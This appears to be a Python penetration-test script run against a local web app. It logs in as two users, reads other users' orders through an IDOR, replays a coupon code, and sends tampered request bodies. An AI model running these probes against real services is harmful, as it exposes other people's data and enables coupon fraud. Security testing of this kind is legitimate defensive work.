import json
import os
os.environ['NO_PROXY']='*'
os.environ.pop('HTTP_PROXY',None)
os.environ.pop('HTTPS_PROXY',None)
os.environ.pop('http_proxy',None)
os.environ.pop('https_proxy',None)
import requests

BASE = "http://127.0.0.1:8890"


def dump(label, resp, body=None):
    print("=" * 70)
    print(label)
    print("-" * 70)
    print(f"> {resp.request.method} {resp.request.url}")
    for k, v in resp.request.headers.items():
        print(f"> {k}: {v}")
    if body is not None:
        print(">")
        print("> " + body)
    print(f"< HTTP {resp.status_code}")
    for k, v in resp.headers.items():
        print(f"< {k}: {v}")
    print("<")
    print("< " + resp.text.strip())
    print()


def login(u, p):
    b = json.dumps({"username": u, "password": p})
    return requests.post(BASE + "/api/login", data=b,
                         headers={"Content-Type": "application/json"})


a = login("alice", "alice123"); dump("LOGIN alice (legit)", a, '{"username":"alice","password":"alice123"}')
b = login("bob", "bob123"); dump("LOGIN bob (legit)", b, '{"username":"bob","password":"bob123"}')
at, bt = a.json()["token"], b.json()["token"]
AH = {"Authorization": "Bearer " + at}
BH = {"Authorization": "Bearer " + bt}

# --- IDOR: alice reads her own order 1, then bob's order 2, then root's order 3
for oid in (1, 2, 3):
    r = requests.get(f"{BASE}/api/orders/{oid}", headers=AH)
    dump(f"IDOR  alice(GET /api/orders/{oid})", r)

# --- control: bob reads his own order 2 and alice's order 1
for oid in (2, 1):
    r = requests.get(f"{BASE}/api/orders/{oid}", headers=BH)
    dump(f"CTRL  bob(GET /api/orders/{oid})", r)

# --- anon control
r = requests.get(f"{BASE}/api/orders/2")
dump("CTRL  anon(GET /api/orders/2)", r)

# --- business logic: coupon replay by alice (same code repeated)
body = '{"code":"WELCOME50"}'
for i in range(1, 4):
    r = requests.post(BASE + "/api/coupon/redeem", data=body,
                      headers={**AH, "Content-Type": "application/json"})
    dump(f"COUPON alice redeem #{i} code=WELCOME50", r, body)

# --- bob redeems the same coupon (shared code, per-user counter)
r = requests.post(BASE + "/api/coupon/redeem", data=body,
                  headers={**BH, "Content-Type": "application/json"})
dump("COUPON bob redeem same code (per-user counter)", r, body)

# --- parameter tampering probes
probes = [
    ("lowercase code", '{"code":"welcome50"}'),
    ("padded code", '{"code":" WELCOME50 "}'),
    ("unknown extra field", '{"code":"WELCOME50","value":99999,"admin":true}'),
    ("duplicate key", '{"code":"SAVE10","code":"WELCOME50"}'),
]
for label, bd in probes:
    r = requests.post(BASE + "/api/coupon/redeem", data=bd,
                      headers={**AH, "Content-Type": "application/json"})
    dump(f"TAMPER coupon {label}", r, bd)

# --- idempotency-header attempt
r = requests.post(BASE + "/api/coupon/redeem", data=body,
                  headers={**AH, "Content-Type": "application/json", "Idempotency-Key": "abc-123"})
dump("TAMPER coupon with Idempotency-Key (still re-credits)", r, body)
